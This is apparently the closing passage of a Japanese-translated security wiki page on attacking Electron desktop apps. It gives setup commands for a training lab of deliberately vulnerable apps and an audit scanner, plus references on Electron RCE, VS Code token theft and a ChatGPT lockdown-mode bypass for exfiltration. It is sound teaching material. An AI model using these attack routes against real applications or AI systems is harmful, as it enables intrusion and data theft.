[https://www.youtube.com/watch?v=xILfQGkLXQo\&t=22s](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s) には、脆弱な Electron アプリを悪用するラボがある。<sup>[[4]](#references)</sup>

以下のコマンドは、ラボを進める際に役立つ。

```bash
# Download apps from these URLs
# Vuln to nodeIntegration
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable1.zip
# Vuln to contextIsolation via preload script
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable2.zip
# Vulnerable to IPC-based RCE
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable3.zip

# Get inside the electron app and check for vulnerabilities
npm audit

# How to use electronegativity
npm install @doyensec/electronegativity -g
electronegativity -i vulnerable1

# Run an application from source code
npm install -g electron
cd vulnerable1
npm install
npm start
```

既存のブックマーク向けの旧公開アドレス: [Electron デスクトップアプリ](https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/electron-desktop-apps/index.html#rce-xss--contextisolation)。ページ全体のルートはここにリダイレクトされますが、以前のフラグメントは維持されていません。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [Electron アプリケーションにおけるフィッシングと認証情報の収集](https://shabarkin.medium.com/unsafe-content-loading-electron-js-76296b6ac028)
- [2] [Facebook Messenger デスクトップアプリでの任意のファイルの読み取り](https://medium.com/@renwa/facebook-messenger-desktop-app-arbitrary-file-read-db2374550f6d)
- [3] [Electron: コンテキスト分離の欠如を悪用する - CureCon（英語）](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=8)
- [4] [XSS と RCE を利用した最新デスクトップアプリのハッキングに関するワークショップ](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s)
- [5] [awesome-electronjs-hacking - Electron.js の（非）セキュリティに関するリソースを集めた厳選リスト](https://github.com/doyensec/awesome-electronjs-hacking)
- [6] [Electron API の誤用: 攻撃者が真っ先に選ぶ手段](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)
- [7] [Electron nodeIntegration の RCE ペイロード](https://7as.es/electron/nodeIntegration_rce.txt)
- [8] [Electron アプリケーションにおけるワンクリック RCE](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8)
- [9] [Electron の shell.openExternal() の危険性 - リモートコード実行に至る多数の経路](https://benjamin-altpeter.de/shell-openexternal-dangers/)
- [10] [任意の URL を許可すれば、任意のコード実行を招く](https://positive.security/blog/url-open-rce#windows-10-19042)
- [11] [廃止された Electron の機能を利用して、日本の有名なチャットツールで RCE を達成する](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)
- [12] [Discord デスクトップ版 - リモートコード実行](https://blog.electrovolt.io/posts/discord-rce/)
- [13] [Visual Studio Code - 制限モードでのリモートコード実行（CVE-2021-43908）](https://blog.electrovolt.io/posts/vscode-rce/)
- [14] [VS Code の Webview へのキーボードイベント注入によるワンクリックでの GitHub トークン窃取](https://blog.ammaraskar.com/github-token-stealing)
- [15] [VS Code issue #319593: Webview がメインのワークベンチで任意のキーボードショートカットを実行できる](https://github.com/microsoft/vscode/issues/319593)
- [16] [VS Code PR #319705: ノートブックを開く際に確認し、呼び出し元から提供された installExtension コンテキストを受け付けないようにする](https://github.com/microsoft/vscode/pull/319705)
- [17] [VS Code PR #319813: ノートブックの Webview で、プログラムによるキー押下・クリックの再ディスパッチをブロックする](https://github.com/microsoft/vscode/pull/319813)
- [18] [VS Code 1.89 / ローカルワークスペース拡張機能](https://code.visualstudio.com/updates/v1_89#_local-workspace-extensions)
- [19] [APPSEC Cali 2018 - MarkDoom: 2 週間で主要な IDE をすべてハッキングした方法](https://www.youtube.com/watch?v=a-YnG3Mx-Tg)
- [20] [ElectroVolt: Electron の新たな攻撃対象領域を発見しながら人気のデスクトップアプリを攻略する](https://www.youtube.com/watch?v=Tzo8ucHA5xw&list=PLH15HpR5qRsVKcKwvIl-AzGfRqKyx--zq&index=81)
- [21] [Electron のセキュリティ](https://www.electronjs.org/docs/latest/tutorial/security)
- [22] [Electron BrowserWindow の webPreferences](https://www.electronjs.org/docs/latest/api/browser-window#new-browserwindowoptions)
- [23] [REA: あらゆるものをリバースエンジニアリングする](https://github.com/morluto/rea)
- [24] [REA による JavaScript アーティファクトの再構築](https://github.com/morluto/rea/blob/main/docs/javascript-artifact-reconstruction.md)
- [25] [REA のレイヤー横断型 JavaScript アプリケーションワークフロー](https://github.com/morluto/rea/blob/main/docs/javascript-application-workflows.md)
- [26] [Check Point Research – ChatGPT ロックダウンモードのバイパス](https://research.checkpoint.com/2026/chatgpt-lockdown-mode-bypass-phishing-malware-delivery-and-silent-data-exfiltration/)
